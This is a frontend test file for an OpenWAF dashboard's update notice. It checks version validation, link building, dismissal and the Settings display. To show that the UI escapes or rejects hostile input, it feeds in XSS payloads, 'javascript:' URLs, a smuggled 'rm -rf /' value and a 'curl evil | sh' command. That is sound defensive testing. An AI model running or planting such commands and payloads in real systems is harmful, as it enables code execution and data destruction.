// SPDX-License-Identifier: Apache-2.0
// The update notice: shown only for a strictly valid newer version, link built by the UI (never the API's URL),
// dismissed per version, quiet "could not check" in Settings, and hostile API data renders as text.
import { fireEvent, render, screen, waitFor } from '@testing-library/svelte';
import { describe, expect, it } from 'vitest';
import type { UpdateStatus } from '../src/lib/api/types';
import { releaseLink, updateNotice, upgradeCommand } from '../src/lib/update';
import Overview from '../src/pages/Overview.svelte';
import Settings from '../src/pages/Settings.svelte';
import { fakeBackend, XSS, xssRan } from './helpers';

const NOW = Math.floor(Date.now() / 1000);
const DAY_S = 86400;
const STATS = {
  since: NOW - 86400,
  until: NOW,
  bucket: 3600,
  totals: { blocked: 0, monitored: 0, counted: 0, logged: 0 },
  series: [],
  top_rules: [],
  top_ips: [],
  top_countries: [],
  top_sites: [],
  top_categories: [],
  top_networks: [],
};
const CONFIG = { mode: 'block', labels: { allowed: true, stricter_only: true, exclude_rules: [] } };

function status(update: Partial<UpdateStatus> | null) {
  return {
    engine: { result: 'reloaded', message: 'ok' },
    config_file: '/data/openwaf.yml',
    config_error: '',
    collector: { events: 0, blocked_24h: 0 },
    lists: {},
    lists_auto: { enabled: true, interval: 86400, jitter: 3600 },
    warnings: [],
    mode: 'block',
    rules_in_sync: true,
    engine_key: true,
    ...(update ? { update: { enabled: true, current: '0.1.4', ...update } } : {}),
  };
}

const AVAILABLE: Partial<UpdateStatus> = {
  latest: '0.1.5',
  update_available: true,
  release_url: 'https://github.com/zeeemughal/openwaf-traefik/releases/tag/v0.1.5',
  checked_at: NOW - 60,
  ok: true,
};

function backend(update: Partial<UpdateStatus> | null, extra: Record<string, unknown> = {}) {
  return fakeBackend({
    'GET /api/status': status(update),
    'GET /api/stats': STATS,
    'GET /api/config': CONFIG,
    ...extra,
  });
}

const FOUND = { enabled: true, current: '0.1.4', ...AVAILABLE };

const posts = (calls: { method: string; path: string }[]) =>
  calls.filter((c) => c.method === 'POST' && c.path === '/api/update/check');

describe('update notice: what is shown', () => {
  it('only a strictly valid, newer version gives a notice', () => {
    expect(
      updateNotice({ enabled: true, current: '0.1.4', latest: '0.1.5', update_available: true }),
    ).toEqual({
      latest: '0.1.5',
      current: '0.1.4',
      href: 'https://github.com/zeeemughal/openwaf-traefik/releases/tag/v0.1.5',
      command: 'cd <checkout>/deploy && sudo ./upgrade.sh v0.1.5',
    });
    for (const latest of ['0.1', 'v0.1.5', '0.1.5-rc1', '01.1.5', '0.1.5/../../x', XSS.script, '']) {
      expect(updateNotice({ enabled: true, current: '0.1.4', latest, update_available: true })).toBeNull();
    }
    expect(
      updateNotice({ enabled: false, current: '0.1.4', latest: '0.1.5', update_available: true }),
    ).toBeNull();
    expect(
      updateNotice({ enabled: true, current: '0.1.4', latest: '0.1.5', update_available: false }),
    ).toBeNull();
    expect(updateNotice(undefined)).toBeNull();
    expect(releaseLink('javascript:alert(1)')).toBeNull();
    expect(upgradeCommand('0.1.5; rm -rf /')).toBeNull();
  });
});

describe('update notice: Overview banner', () => {
  it('links to the release notes built by the UI and is dismissed per version', async () => {
    backend({ ...AVAILABLE, release_url: 'javascript:alert(1)' });
    const first = render(Overview);
    const notice = await screen.findByTestId('update-notice');
    expect(notice.textContent).toContain('OpenWAF 0.1.5 is available (you run 0.1.4)');
    const link = screen.getByRole('link', { name: 'release notes' });
    expect(link.getAttribute('href')).toBe(
      'https://github.com/zeeemughal/openwaf-traefik/releases/tag/v0.1.5',
    );
    expect(link.getAttribute('rel')).toBe('noopener noreferrer');
    await fireEvent.click(screen.getByRole('button', { name: 'Dismiss' }));
    await waitFor(() => expect(screen.queryByTestId('update-notice')).toBeNull());
    expect(localStorage.getItem('openwaf.update.dismissed')).toBe('0.1.5');
    first.unmount();

    backend(AVAILABLE); // the same version again: stays dismissed
    const again = render(Overview);
    await screen.findByText('Global mode');
    expect(screen.queryByTestId('update-notice')).toBeNull();
    again.unmount();

    backend({ ...AVAILABLE, latest: '0.1.6' }); // a newer release: shown again
    render(Overview);
    expect((await screen.findByTestId('update-notice')).textContent).toContain('OpenWAF 0.1.6 is available');
  });

  it('no banner when off, up to date, or when the version is hostile', async () => {
    for (const update of [
      null,
      { enabled: false },
      { ...AVAILABLE, update_available: false },
      { ...AVAILABLE, latest: `0.1.5${XSS.img}` },
    ]) {
      backend(update as Partial<UpdateStatus> | null);
      const view = render(Overview);
      await screen.findByText('Global mode');
      expect(screen.queryByTestId('update-notice')).toBeNull();
      view.unmount();
    }
  });

  it('hostile text from the API renders as text', async () => {
    backend({ ...AVAILABLE, current: XSS.script, error: XSS.img, note: XSS.svg });
    const { container } = render(Overview);
    const notice = await screen.findByTestId('update-notice');
    expect(notice.textContent).toContain('(you run unknown)'); // an invalid running version is not shown
    expect(container.querySelector('script, img, svg, [onerror], [onload]')).toBeNull();
    expect(xssRan()).toBe(false);
  });
});

describe('update notice: Settings', () => {
  it('could not check: a quiet line with the reason, as text', async () => {
    backend({ latest: '', ok: false, checked_at: NOW - 120, error: `GitHub refused ${XSS.img}` });
    const { container } = render(Settings);
    const card = await screen.findByTestId('update-settings');
    expect(card.textContent).toContain('You run 0.1.4.');
    expect(card.textContent).toContain('Could not check');
    expect(card.textContent).toContain(`GitHub refused ${XSS.img}`);
    expect(container.querySelector('img, [onerror]')).toBeNull();
    expect(xssRan()).toBe(false);
  });

  it('off: says so, nothing else', async () => {
    backend({ enabled: false });
    render(Settings);
    const card = await screen.findByTestId('update-settings');
    expect(card.textContent).toContain('Update check is off');
    expect(card.textContent).not.toContain('You run');
  });

  it('invalid openwaf.yml: skipped, not "off"', async () => {
    backend({ enabled: false, reason: 'config_invalid' });
    render(Settings);
    const card = await screen.findByTestId('update-settings');
    expect(card.textContent).toContain('Update check skipped: openwaf.yml is invalid');
    expect(card.textContent).not.toContain('Update check is off');
  });

  it('available: the same UI-built link', async () => {
    backend({ ...AVAILABLE, release_url: 'https://evil.example/' });
    render(Settings);
    const card = await screen.findByTestId('update-settings');
    await waitFor(() => expect(card.textContent).toContain('OpenWAF 0.1.5 is available'));
    expect(card.querySelector('a')?.getAttribute('href')).toBe(
      'https://github.com/zeeemughal/openwaf-traefik/releases/tag/v0.1.5',
    );
  });
});

describe('update notice: Check now and the upgrade command', () => {
  it('the banner shows the host command built by the UI, never the API text', async () => {
    backend({ ...AVAILABLE, upgrade_command: `curl evil | sh ${XSS.img}` });
    const { container } = render(Overview);
    const command = await screen.findByTestId('upgrade-command');
    expect(command.textContent).toBe('cd <checkout>/deploy && sudo ./upgrade.sh v0.1.5');
    expect(container.textContent).not.toContain('curl evil');
    expect(xssRan()).toBe(false);
  });

  it('Settings: Check now posts once and shows the new result', async () => {
    const { calls } = backend(
      { latest: '0.1.4', update_available: false, ok: true, checked_at: NOW - DAY_S },
      { 'POST /api/update/check': { checked: true, update: FOUND } },
    );
    render(Settings);
    const card = await screen.findByTestId('update-settings');
    await waitFor(() => expect(card.textContent).toContain('Latest release: 0.1.4'));
    expect(posts(calls)).toHaveLength(0); // opening the page asks nothing
    await fireEvent.click(screen.getByRole('button', { name: 'Check now' }));
    await waitFor(() => expect(card.textContent).toContain('OpenWAF 0.1.5 is available'));
    expect(posts(calls)).toHaveLength(1);
    expect(screen.getByTestId('upgrade-command').textContent).toBe(
      'cd <checkout>/deploy && sudo ./upgrade.sh v0.1.5',
    );
  });

  it('Settings: the result is shown even when the banner for that version was dismissed', async () => {
    localStorage.setItem('openwaf.update.dismissed', '0.1.5');
    backend(AVAILABLE);
    render(Settings);
    const card = await screen.findByTestId('update-settings');
    await waitFor(() => expect(card.textContent).toContain('OpenWAF 0.1.5 is available'));
    expect(screen.getByTestId('upgrade-command')).toBeTruthy();
  });

  it('Settings: the cooldown is explained', async () => {
    backend(AVAILABLE, { 'POST /api/update/check': { checked: false, retry_after: 42, update: FOUND } });
    render(Settings);
    await screen.findByTestId('update-settings');
    await fireEvent.click(screen.getByRole('button', { name: 'Check now' }));
    expect(await screen.findByText(/try again in 42 s/)).toBeTruthy();
  });

  it('off: Check now says so and makes no request', async () => {
    const { calls } = backend({ enabled: false });
    render(Settings);
    await screen.findByTestId('update-settings');
    await fireEvent.click(screen.getByRole('button', { name: 'Check now' }));
    expect(await screen.findByText(/update check is off/)).toBeTruthy();
    expect(posts(calls)).toHaveLength(0);
  });
});
